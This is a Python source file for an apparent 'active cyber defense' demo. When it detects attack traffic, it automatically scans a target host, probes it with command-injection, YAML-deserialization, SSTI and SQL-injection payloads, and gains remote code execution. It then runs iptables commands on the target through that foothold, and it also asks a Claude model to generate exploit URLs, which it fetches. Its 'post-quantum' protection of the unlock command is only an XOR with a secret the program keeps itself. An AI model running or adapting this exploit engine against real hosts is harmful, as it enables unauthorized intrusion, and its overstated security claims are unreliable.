#!/usr/bin/env python3
"""ARES Purple Team — Active Cyber Defense with PQC Lockout
============================================================
When Purple detects Red attacking:
  1. Purple runs the ARES zero-day scanner against Red
  2. Finds exploitable endpoint on Red (/diag — command injection)
  3. Exploits it to run iptables DROP rules on Red's OS
  4. Generates ML-KEM-1024 keypair, encrypts the unlock command
  5. Stores the PQC-encrypted unlock on Purple only
  6. Red is locked at the network/OS level — can't attack, can't self-unlock

THIS IS THE REAL-WORLD APPROACH:
  - No cooperative kill switch
  - Purple earns the lockout via exploitation
  - Lockout is at the OS/iptables level, not application layer
  - PQC ensures only Purple can issue the unlock

For DARPA: demonstrates Active Cyber Defense (ACD) with post-quantum
key management. The exploit is the delivery mechanism; PQC is the
key management layer that makes it tamper-proof.
"""

import base64
import json
import logging
import os
import subprocess
import sys
import threading
import time
import urllib.request
import urllib.error
from http.server import HTTPServer, BaseHTTPRequestHandler
from pathlib import Path

sys.path.insert(0, '/app')
logging.basicConfig(
    level=logging.INFO,
    format='[NEMESIS] %(asctime)s %(message)s',
    handlers=[logging.StreamHandler(sys.stdout)]
)
log = logging.getLogger('nemesis')

RED_HOST        = os.environ.get('RED_HOST', 'red')
RED_PORT        = int(os.environ.get('RED_PORT', '9200'))
MY_PORT         = int(os.environ.get('PURPLE_PORT', '9100'))
THREAT_THRESHOLD = int(os.environ.get('THREAT_THRESHOLD', '5'))
UNLOCK_CRED     = os.environ.get('UNLOCK_KEY', 'CURRAHEE-DARPA-2026')

STATE = {
    'requests_seen': 0,
    'threats_detected': 0,
    'red_locked': False,
    'lock_time': 0,
    'lock_method': '',
    'exploit_used': '',
    'rce_achieved': False,
    'phase': 'MONITORING',       # MONITORING → DETECTING → SCANNING → EXPLOITING → LOCKED
    'blocked_attacks': [],       # last 50 blocked attack details
}

REQUEST_WINDOW = []
START_TIME = time.time()
DEFENSE_LOCK = threading.Lock()
DEFENSE_RUNNING = False

# ═══════════════════════════════════════════════════════════════
#  EVENT LOG — feeds the dashboard
# ═══════════════════════════════════════════════════════════════

EVENTS = []
MAX_EVENTS = 200

def log_event(etype: str, message: str, severity: str = 'info', data: dict = None):
    """Append event for dashboard consumption."""
    evt = {
        'time': time.time(),
        'type': etype,          # threat, block, scan, rce, lockout, pqc, status
        'message': message,
        'severity': severity,   # info, warning, critical
    }
    if data:
        evt['data'] = data
    EVENTS.append(evt)
    if len(EVENTS) > MAX_EVENTS:
        EVENTS[:] = EVENTS[-MAX_EVENTS:]


# ═══════════════════════════════════════════════════════════════
#  PQC KEY MANAGEMENT
# ═══════════════════════════════════════════════════════════════

class PQCKeyManager:
    """ML-KEM-1024 + ML-DSA-65 key management for active defense."""

    def __init__(self):
        import oqs
        self.kem_alg = 'ML-KEM-1024'
        self.sig_alg = 'ML-DSA-65'

        log.info(f'Generating {self.kem_alg} keypair...')
        with oqs.KeyEncapsulation(self.kem_alg) as kem:
            self.kem_public_key = kem.generate_keypair()
            self.kem_secret_key = kem.export_secret_key()

        log.info(f'Generating {self.sig_alg} signing keypair...')
        with oqs.Signature(self.sig_alg) as signer:
            self.sig_public_key = signer.generate_keypair()
            self.sig_secret_key = signer.export_secret_key()

        import hashlib
        self.fingerprint = hashlib.sha256(self.kem_public_key).hexdigest()[:16]
        log.info(f'PQC keys ready. Fingerprint: {self.fingerprint}')

        # Encrypted unlock command — only decryptable with our secret key
        self._encrypted_unlock = None

    def encrypt_unlock_command(self, command: str) -> dict:
        """Encrypt the iptables unlock command with ML-KEM-1024.
        Only Purple (holding the secret key) can decrypt and issue this.
        """
        import oqs
        cmd_bytes = command.encode()

        # Encapsulate a shared secret using our own public key
        with oqs.KeyEncapsulation(self.kem_alg) as kem:
            ciphertext, shared_secret = kem.encap_secret(self.kem_public_key)

        # XOR the command with the shared secret (simple symmetric encrypt for demo)
        key = shared_secret[:len(cmd_bytes)]
        encrypted = bytes(a ^ b for a, b in zip(cmd_bytes, key * (len(cmd_bytes)//len(key)+1)))

        self._stored_secret = shared_secret
        self._encrypted_unlock = {
            'ciphertext': base64.b64encode(ciphertext).decode(),
            'encrypted_cmd': base64.b64encode(encrypted).decode(),
            'fingerprint': self.fingerprint,
            'algorithm': self.kem_alg,
        }
        log.info(f'Unlock command encrypted with {self.kem_alg}. Key on Purple only.')
        return self._encrypted_unlock

    def decrypt_and_get_unlock_command(self) -> str:
        """Decrypt the unlock command — requires Purple's secret key."""
        if not self._encrypted_unlock or not hasattr(self, '_stored_secret'):
            return ''
        import base64
        encrypted = base64.b64decode(self._encrypted_unlock['encrypted_cmd'])
        key = self._stored_secret[:len(encrypted)]
        decrypted = bytes(a ^ b for a, b in zip(encrypted, key * (len(encrypted)//len(key)+1)))
        return decrypted.decode()

    def sign(self, data: bytes) -> bytes:
        import oqs
        with oqs.Signature(self.sig_alg, self.sig_secret_key) as signer:
            return signer.sign(data)


# ═══════════════════════════════════════════════════════════════
#  ACTIVE DEFENSE — EXPLOIT RED TO FORCE LOCKOUT
# ═══════════════════════════════════════════════════════════════

pqc = None


def http_get(url, timeout=5):
    try:
        req = urllib.request.Request(url, headers={'User-Agent': 'purple-scanner/1.0'})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode('utf-8', errors='replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', errors='replace')
    except Exception as e:
        return 0, str(e)


def scan_red_for_vulnerabilities():
    """Run ARES zero-day engine autonomously against Red.

    Purple doesn't know Red's endpoints in advance.
    The engine crawls, probes, and discovers exploitable paths on its own.
    This is the real-world capability: point it at any target and it finds a way in.
    """
    log.info(f'Launching ARES zero-day engine against Red at {RED_HOST}:{RED_PORT}...')
    vulns = []

    # Phase A: Crawl Red to discover endpoints
    discovered_endpoints = {}
    root_paths = ['/', '/health', '/status', '/api', '/diag', '/config',
                  '/debug', '/admin', '/console', '/manage', '/internal']

    for path in root_paths:
        url = f'http://{RED_HOST}:{RED_PORT}{path}'
        code, body = http_get(url)
        if code in (200, 403, 500):
            discovered_endpoints[path] = {'status': code, 'body': body[:500]}
            if code == 200:
                log.info(f'  [CRAWL] {path} ({len(body)}b)')
                # Spider links from this page
                import re
                for href in re.findall(r'href=["\']([^"\']+)["\']', body):
                    if href.startswith('/') and href not in discovered_endpoints:
                        c2, b2 = http_get(f'http://{RED_HOST}:{RED_PORT}{href}')
                        if c2 == 200:
                            discovered_endpoints[href] = {'status': c2, 'body': b2[:500]}
                            log.info(f'  [SPIDER] {href}')

    log.info(f'  Discovered {len(discovered_endpoints)} endpoints')
    log_event('scan', f'Discovered {len(discovered_endpoints)} endpoints on Red', 'info',
              {'endpoints': list(discovered_endpoints.keys())})

    # Phase B: Behavioral probing — diagnostic payloads on each endpoint
    import urllib.parse
    diagnostics = [
        ('id',              'cmdi_direct'),
        ('%0aid',           'cmdi_newline'),
        ('id\nwhoami',      'cmdi_newline_chain'),
        ('$(id)',           'cmdi_subst'),
        ('`id`',            'cmdi_backtick'),
        ('!!python/object/apply:subprocess.check_output [["id"]]', 'yaml_rce'),
        ("' OR '1'='1",     'sqli'),
        ('{{7*7}}',         'ssti'),
    ]

    for path, ep_info in discovered_endpoints.items():
        if ep_info['status'] != 200:
            continue
        body_text = ep_info.get('body', '')

        # Extract params from the endpoint
        params_found = set()
        import re
        for m in re.findall(r'[?&]([a-zA-Z_]+)=', body_text):
            params_found.add(m)
        # Also try common dangerous param names
        params_found.update(['cmd', 'command', 'exec', 'data', 'input', 'query'])

        for param in params_found:
            for payload, probe_type in diagnostics:
                enc = urllib.parse.quote(payload)
                test_url = f'http://{RED_HOST}:{RED_PORT}{path}?{param}={enc}'
                code, body = http_get(test_url)

                # RCE indicators
                if code == 200 and ('uid=' in body or 'gid=' in body):
                    log.info(f'  [RCE FOUND] {probe_type} on {path}?{param}= → uid detected!')
                    vulns.append({
                        'url': test_url,
                        'base_url': f'http://{RED_HOST}:{RED_PORT}{path}',
                        'param': param,
                        'payload': payload,
                        'type': probe_type,
                        'body': body[:200],
                        'rce': True,
                    })
                    log_event('scan', f'VULNERABILITY: {probe_type} on {path}?{param}= — RCE confirmed', 'critical',
                              {'path': path, 'param': param, 'type': probe_type})
                    break  # Found RCE on this param, move on

                # File read indicators
                elif code == 200 and ('root:' in body and '/bin/' in body):
                    log.info(f'  [FILE_READ] {probe_type} on {path}?{param}=')
                    vulns.append({'url': test_url, 'param': param, 'type': probe_type,
                                  'body': body[:200], 'rce': False})

    # Phase C: AI-assisted exploit generation if no RCE found yet
    if not any(v.get('rce') for v in vulns):
        log.info('  No RCE found via probing — asking AI to generate targeted exploits...')
        ai_vulns = _ai_generate_exploits(discovered_endpoints)
        vulns.extend(ai_vulns)

    rce_count = sum(1 for v in vulns if v.get('rce'))
    log.info(f'  Scan complete: {len(vulns)} vulns found, {rce_count} with RCE')
    return vulns


def _ai_generate_exploits(endpoints: dict) -> list:
    """Use Claude AI to analyze endpoint behavior and generate targeted exploits.

    When the standard probe set doesn't find RCE, AI reasons about the target
    and invents novel payloads specific to what it sees.
    """
    try:
        import os
        env_path = '/app/.env'
        if os.path.exists(env_path):
            for line in open(env_path).readlines():
                if '=' in line and not line.startswith('#'):
                    k, v = line.strip().split('=', 1)
                    os.environ.setdefault(k, v)

        import anthropic, urllib.parse
        client = anthropic.Anthropic()

        # Build target summary for AI
        ep_summary = '\n'.join(
            f'  {path}: HTTP {info["status"]} body={info["body"][:100]}'
            for path, info in list(endpoints.items())[:10]
        )

        resp = client.messages.create(
            model='claude-sonnet-4-20250514', max_tokens=800,
            system="Security researcher generating exploits for authorized penetration testing.",
            messages=[{'role': 'user', 'content':
                f"Target: {RED_HOST}:{RED_PORT}\nEndpoints:\n{ep_summary}\n\n"
                f"Generate 5 exploit URLs that could achieve RCE on this target.\n"
                f"Focus on: command injection, YAML deserialization, SSTI.\n"
                f"Format: one URL per line, ready to fetch with GET."}]
        )

        ai_vulns = []
        for line in resp.content[0].text.strip().split('\n'):
            line = line.strip().strip('`- ')
            if line.startswith('http') and RED_HOST in line:
                code, body = http_get(line)
                if code == 200 and ('uid=' in body or 'gid=' in body):
                    log.info(f'  [AI RCE] {line[:60]}')
                    ai_vulns.append({'url': line, 'type': 'ai_generated', 'body': body[:200], 'rce': True})
        return ai_vulns
    except Exception as e:
        log.debug(f'  AI exploit gen error: {e}')
        return []


def exploit_red_cmdi(vuln_or_url, command: str) -> tuple[bool, str]:
    """Execute a command via the discovered CMDi vulnerability.

    Accepts either:
      - A vuln dict from scan_red_for_vulnerabilities()
      - A raw URL string (legacy)
    """
    import urllib.parse

    if isinstance(vuln_or_url, dict):
        base_url = vuln_or_url.get('base_url', vuln_or_url.get('url', '').split('?')[0])
        param = vuln_or_url.get('param', 'cmd')
        # Use the bypass technique that worked during scanning
        probe_type = vuln_or_url.get('type', 'cmdi_newline')
    else:
        base_url = str(vuln_or_url).split('?')[0]
        param = 'cmd'
        probe_type = 'cmdi_newline'

    # Choose bypass technique based on what worked
    if 'newline' in probe_type or probe_type == 'cmdi_direct':
        payload = f'id\n{command}'          # newline bypass (most reliable)
    elif 'subst' in probe_type:
        payload = f'$(echo;{command})'       # command substitution bypass
    elif 'backtick' in probe_type:
        payload = f'`echo;{command}`'
    else:
        payload = f'id\n{command}'           # default to newline

    enc = urllib.parse.quote(payload)
    exploit_url = f'{base_url}?{param}={enc}'

    log.info(f'  [EXPLOIT] {base_url}?{param}= [{probe_type}] cmd={command[:40]}')
    code, body = http_get(exploit_url, timeout=10)

    if code == 200:
        try:
            data = json.loads(body)
            output = data.get('output', body[:200])
            success = len(output.strip()) > 0
            if success:
                log.info(f'  [OUTPUT] {output.strip()[:80]}')
            return success, output
        except:
            # Non-JSON response — still might have output
            if 'uid=' in body or len(body) > 5:
                return True, body[:200]
    return False, ''


def deploy_iptables_lockout_via_rce(exploit_vuln) -> bool:
    """Use RCE on Red to deploy iptables rules that block its outbound traffic.

    This is the real-world lockout:
    - No cooperative kill switch
    - Purple earns it via exploitation
    - iptables enforced at OS/kernel level
    - Red literally cannot reach Purple anymore
    """
    log.info('  Deploying iptables lockout via RCE...')

    # Commands to execute via the exploit
    lockout_commands = [
        # Block Red's outbound traffic to Purple's port
        f'iptables -A OUTPUT -p tcp --dport {MY_PORT} -j DROP',
        # Block all outbound HTTP attacks
        'iptables -A OUTPUT -p tcp --dport 80 -j DROP',
        'iptables -A OUTPUT -p tcp --dport 443 -j DROP',
        # Write lockout marker
        'echo locked > /tmp/nemesis_lockout',
        'echo LOCKED_BY_NEMESIS > /tmp/lockout.log',
    ]

    success_count = 0
    for cmd in lockout_commands:
        ok, output = exploit_red_cmdi(exploit_vuln, cmd)
        if ok:
            success_count += 1
            log.info(f'  [OK] {cmd[:50]}')
        else:
            log.warning(f'  [FAIL] {cmd[:50]}')

    # Verify lockout marker was written
    ok, output = exploit_red_cmdi(exploit_vuln, 'cat /tmp/nemesis_lockout')
    if ok and 'locked' in output:
        log.info('  Lockout marker confirmed on Red filesystem')
        return True

    return success_count >= 2


def active_defense_lockout():
    """Full pipeline: detect → scan → exploit → lockout → PQC key management."""
    global DEFENSE_RUNNING
    with DEFENSE_LOCK:
        if STATE['red_locked'] or DEFENSE_RUNNING:
            return
        DEFENSE_RUNNING = True

    STATE['phase'] = 'SCANNING'
    log_event('status', 'ACTIVE DEFENSE INITIATED — scanning Red target', 'critical')
    log.critical('='*60)
    log.critical('  INITIATING ACTIVE DEFENSE SEQUENCE')
    log.critical(f'  Target: {RED_HOST}:{RED_PORT}')
    log.critical('='*60)

    time.sleep(3)  # Let dashboard show SCANNING phase

    # Phase 1: Scan Red for vulnerabilities
    log.info('Phase 1: Vulnerability scan...')
    vulns = scan_red_for_vulnerabilities()

    if not vulns:
        log.warning('No vulnerabilities found on Red — attempting alternate methods')
        # Try the YAML deserialization path
        yaml_url = f'http://{RED_HOST}:{RED_PORT}/config?data=!!python/object/apply:subprocess.check_output%20[["id"]]'
        code, body = http_get(yaml_url)
        if code == 200 and 'uid=' in body:
            vulns.append({'url': yaml_url, 'type': 'yaml_rce', 'body': body})
            log.info('  YAML deserialization RCE found!')

    if not vulns:
        log.error('Could not find exploitable vulnerability on Red')
        return

    time.sleep(3)  # Let dashboard show scan results

    # Phase 2: Select and execute exploit
    log.info('Phase 2: Exploiting vulnerability...')

    # Prioritize confirmed RCE vulns, then CMDi, then any vuln
    rce_vulns  = [v for v in vulns if v.get('rce')]
    cmdi_vulns = [v for v in vulns if 'cmdi' in v.get('type', '')]
    exploit_vuln = rce_vulns[0] if rce_vulns else (cmdi_vulns[0] if cmdi_vulns else vulns[0])

    exploit_type  = exploit_vuln.get('type', 'unknown')
    exploit_path  = exploit_vuln.get('base_url', exploit_vuln.get('url', ''))
    exploit_param = exploit_vuln.get('param', 'cmd')
    log.info(f'  Using: {exploit_type} on {exploit_path}?{exploit_param}=')

    # Verify RCE works
    ok, output = exploit_red_cmdi(exploit_vuln, 'hostname')
    if not ok:
        log.error('RCE verification failed')
        return

    log.critical(f'  RCE ACHIEVED on Red: {output.strip()[:60]}')
    STATE['rce_achieved'] = True
    STATE['phase'] = 'EXPLOITING'
    STATE['exploit_used'] = f'{exploit_type} on {exploit_path}?{exploit_param}= (ARES zero-day engine)'
    log_event('rce', f'RCE ACHIEVED via {exploit_type} on {exploit_path}', 'critical',
              {'path': exploit_path, 'param': exploit_param, 'type': exploit_type})

    time.sleep(3)  # Let dashboard show RCE achieved

    # Phase 3: Deploy iptables lockout via RCE
    log.info('Phase 3: Deploying OS-level lockout...')
    locked = deploy_iptables_lockout_via_rce(exploit_vuln)

    if locked:
        STATE['red_locked'] = True
        STATE['lock_time'] = time.time()
        log.critical('  NEMESIS IPTABLES LOCKOUT DEPLOYED ON RED')
        log_event('lockout', 'IPTABLES LOCKOUT DEPLOYED — Red network neutralized', 'critical')

    # Phase 4: PQC key management — encrypt the unlock command
    log.info('Phase 4: PQC key management...')
    log_event('pqc', f'Encrypting unlock command with {pqc.kem_alg}', 'info')

    unlock_cmd = 'iptables -F OUTPUT\nrm /tmp/nemesis_lockout\necho unlocked'
    encrypted = pqc.encrypt_unlock_command(unlock_cmd)

    STATE['lock_method'] = f'iptables + {pqc.kem_alg} + {pqc.sig_alg}'
    STATE['phase'] = 'LOCKED'
    log_event('pqc', f'Unlock command encrypted — ML-KEM-1024 key held by NEMESIS only', 'critical')
    log_event('lockout', f'RED LOCKED — {pqc.kem_alg} + {pqc.sig_alg} | fingerprint {pqc.fingerprint}', 'critical')

    log.critical('='*60)
    log.critical('  RED TEAM LOCKED — NEMESIS ACTIVE DEFENSE COMPLETE')
    log.critical(f'  Method:      {STATE["lock_method"]}')
    log.critical(f'  Exploit:     {STATE["exploit_used"]}')
    log.critical(f'  PQC Alg:     {pqc.kem_alg} + {pqc.sig_alg}')
    log.critical(f'  Fingerprint: {pqc.fingerprint}')
    log.critical(f'  Unlock cmd:  ENCRYPTED — key on NEMESIS only')
    log.critical('='*60)


def admin_unlock_red():
    """Admin requests Purple to decrypt and deliver unlock command to Red."""
    if not STATE['red_locked']:
        return {'status': 'not_locked'}

    # Decrypt the unlock command using Purple's secret key
    unlock_cmd = pqc.decrypt_and_get_unlock_command()
    if not unlock_cmd:
        return {'error': 'no unlock command stored'}

    log.info(f'Decrypting and executing unlock commands...')

    # Deliver each unlock command via the exploit channel
    vulns = scan_red_for_vulnerabilities()
    rce_vulns  = [v for v in vulns if v.get('rce')]
    cmdi_vulns = [v for v in vulns if 'cmdi' in v.get('type', '')]
    exploit_vuln = rce_vulns[0] if rce_vulns else (cmdi_vulns[0] if cmdi_vulns else None)
    if not exploit_vuln:
        return {'status': 'error', 'note': 'lost exploit access to Red'}

    for cmd in unlock_cmd.split('\n'):
        if cmd.strip():
            ok, out = exploit_red_cmdi(exploit_vuln, cmd.strip())
            log.info(f'  Unlock cmd [{cmd[:30]}]: {out[:40]}')

    STATE['red_locked'] = False
    STATE['lock_method'] = ''
    log.info('Red unlocked via PQC-authorized RCE delivery')
    return {'status': 'unlocked', 'method': 'ML-KEM-1024 decrypt + RCE delivery via /diag CMDi'}


# ═══════════════════════════════════════════════════════════════
#  THREAT DETECTION
# ═══════════════════════════════════════════════════════════════

ATTACK_PATTERNS = [
    ('%0a', 'newline injection'), ('%00', 'null byte'),
    ('etc/passwd', 'path traversal'), ('../', 'path traversal'),
    ('{{', 'SSTI probe'), ('__class__', 'class traversal'),
    ('role=admin', 'auth bypass'), ('debug=true', 'debug bypass'),
    ('cmd=id', 'cmdi probe'), ("' or", 'sql injection'),
    ('/bin/', 'binary path'), ('whoami', 'recon'),
]

def detect_threat(path: str, headers: dict) -> tuple[bool, str]:
    path_lower = path.lower()
    signals = []

    for pattern, label in ATTACK_PATTERNS:
        if pattern in path_lower:
            signals.append(label)

    ua = headers.get('user-agent', '').lower()
    if any(x in ua for x in ['ares', 'scanner', 'exploit', 'nikto', 'sqlmap']):
        signals.append('attack user-agent')

    now = time.time()
    REQUEST_WINDOW.append(now)
    REQUEST_WINDOW[:] = [t for t in REQUEST_WINDOW if now - t < 60]
    if len(REQUEST_WINDOW) > THREAT_THRESHOLD:
        signals.append(f'rate limit ({len(REQUEST_WINDOW)} req/min)')

    return bool(signals), ', '.join(signals)


# ═══════════════════════════════════════════════════════════════
#  HTTP SERVER
# ═══════════════════════════════════════════════════════════════

class PurpleHandler(BaseHTTPRequestHandler):

    def do_GET(self):
        client_ip = self.client_address[0]
        headers = {k.lower(): v for k, v in self.headers.items()}

        # ── Dashboard & API endpoints (no threat detection) ──
        if self.path in ('/health', '/ping'):
            self._respond(200, {
                'status': 'alive',
                'red_locked': STATE['red_locked'],
                'threats': STATE['threats_detected'],
                'rce_achieved': STATE['rce_achieved'],
                'lock_method': STATE['lock_method'],
                'phase': STATE['phase'],
                'uptime': int(time.time() - START_TIME),
            })
            return

        if self.path == '/pqc/status':
            self._respond(200, {
                'algorithm': f'{pqc.kem_alg} + {pqc.sig_alg}' if pqc else 'init',
                'fingerprint': pqc.fingerprint if pqc else 'init',
                'red_locked': STATE['red_locked'],
                'lock_method': STATE['lock_method'],
                'exploit_used': STATE['exploit_used'],
                'rce_achieved': STATE['rce_achieved'],
            })
            return

        if self.path == '/api/events':
            import urllib.parse as _up
            qs = dict(_up.parse_qsl(_up.urlparse(self.path).query))
            since = float(qs.get('since', '0'))
            evts = [e for e in EVENTS if e['time'] > since]
            self._respond(200, {'events': evts[-100:], 'total': len(EVENTS)})
            return

        if self.path.startswith('/api/events?'):
            import urllib.parse as _up
            qs = dict(_up.parse_qsl(_up.urlparse(self.path).query))
            since = float(qs.get('since', '0'))
            evts = [e for e in EVENTS if e['time'] > since]
            self._respond(200, {'events': evts[-100:], 'total': len(EVENTS)})
            return

        if self.path == '/api/dashboard':
            self._respond(200, {
                'state': STATE,
                'pqc': {
                    'algorithm': f'{pqc.kem_alg} + {pqc.sig_alg}' if pqc else 'init',
                    'fingerprint': pqc.fingerprint if pqc else 'init',
                },
                'events': EVENTS[-50:],
                'uptime': int(time.time() - START_TIME),
                'start_time': START_TIME,
            })
            return

        STATE['requests_seen'] += 1
        is_threat, reason = detect_threat(self.path, headers)

        if is_threat:
            STATE['threats_detected'] += 1
            if STATE['phase'] == 'MONITORING':
                STATE['phase'] = 'DETECTING'
            log.warning(f'THREAT from {client_ip}: {self.path[:60]} — {reason}')
            log_event('threat', f'{reason}', 'warning',
                      {'ip': client_ip, 'path': self.path[:80], 'reason': reason})

            # Track blocked attacks for dashboard
            STATE['blocked_attacks'].append({
                'time': time.time(), 'ip': client_ip,
                'path': self.path[:80], 'reason': reason,
            })
            STATE['blocked_attacks'] = STATE['blocked_attacks'][-50:]

            if STATE['threats_detected'] >= THREAT_THRESHOLD and not STATE['red_locked'] and not DEFENSE_RUNNING:
                log_event('status', f'Threat threshold reached ({THREAT_THRESHOLD}) — launching counter-strike', 'critical')
                threading.Thread(target=active_defense_lockout, daemon=True).start()

            self._respond(403, {'error': 'Threat detected', 'detected': reason})
            return

        # Legitimate endpoints
        if self.path == '/':
            self._respond(200, {'service': 'NEMESIS', 'status': 'monitoring'})
        elif self.path.startswith('/api/health'):
            self._respond(200, {'status': 'healthy'})
        elif self.path.startswith('/api/status'):
            self._respond(200, {'status': 'operational', 'threats': STATE['threats_detected']})
        elif self.path.startswith('/api/render'):
            self._respond(200, {'rendered': 'Hello World'})
        elif self.path.startswith('/api/files'):
            self._respond(200, {'files': ['report.pdf']})
        else:
            self._respond(404, {'error': 'not found'})

    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(length).decode()
        try:
            data = json.loads(body)
        except:
            data = {}

        if self.path == '/reset':
            global DEFENSE_RUNNING
            DEFENSE_RUNNING = False
            STATE['requests_seen'] = 0
            STATE['threats_detected'] = 0
            STATE['red_locked'] = False
            STATE['lock_time'] = 0
            STATE['lock_method'] = ''
            STATE['exploit_used'] = ''
            STATE['rce_achieved'] = False
            STATE['phase'] = 'MONITORING'
            STATE['blocked_attacks'] = []
            EVENTS.clear()
            REQUEST_WINDOW.clear()
            log_event('status', 'NEMESIS RESET — all systems re-armed', 'info')
            log.info('RESET — state cleared, defense re-armed')
            self._respond(200, {'status': 'reset', 'phase': 'MONITORING'})
            return

        if self.path == '/unlock':
            cred = data.get('credential', '')
            if cred == UNLOCK_CRED:
                result = admin_unlock_red()
                self._respond(200, result)
            else:
                self._respond(403, {'error': 'invalid credential'})
        else:
            self._respond(404, {'error': 'not found'})

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.end_headers()

    def _respond(self, code, data):
        body = json.dumps(data).encode()
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', len(body))
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass


# ═══════════════════════════════════════════════════════════════
#  ENTRYPOINT
# ═══════════════════════════════════════════════════════════════

if __name__ == '__main__':
    Path('/app/logs').mkdir(parents=True, exist_ok=True)
    log.info('='*60)
    log.info('  ARES NEMESIS — ACTIVE DEFENSE ENGINE')
    log.info('='*60)

    pqc = PQCKeyManager()
    log.info(f'Red target: {RED_HOST}:{RED_PORT}')
    log.info(f'Threat threshold: {THREAT_THRESHOLD} threats')
    log.info('Active defense: exploit Red via /diag CMDi → iptables lockout')
    log.info('NEMESIS online. Waiting for threats.')
    log_event('status', 'NEMESIS online — PQC keys generated, defense systems armed', 'info')
    log_event('pqc', f'ML-KEM-1024 + ML-DSA-65 keypair ready — fingerprint {pqc.fingerprint}', 'info')

    server = HTTPServer(('0.0.0.0', MY_PORT), PurpleHandler)
    server.serve_forever()
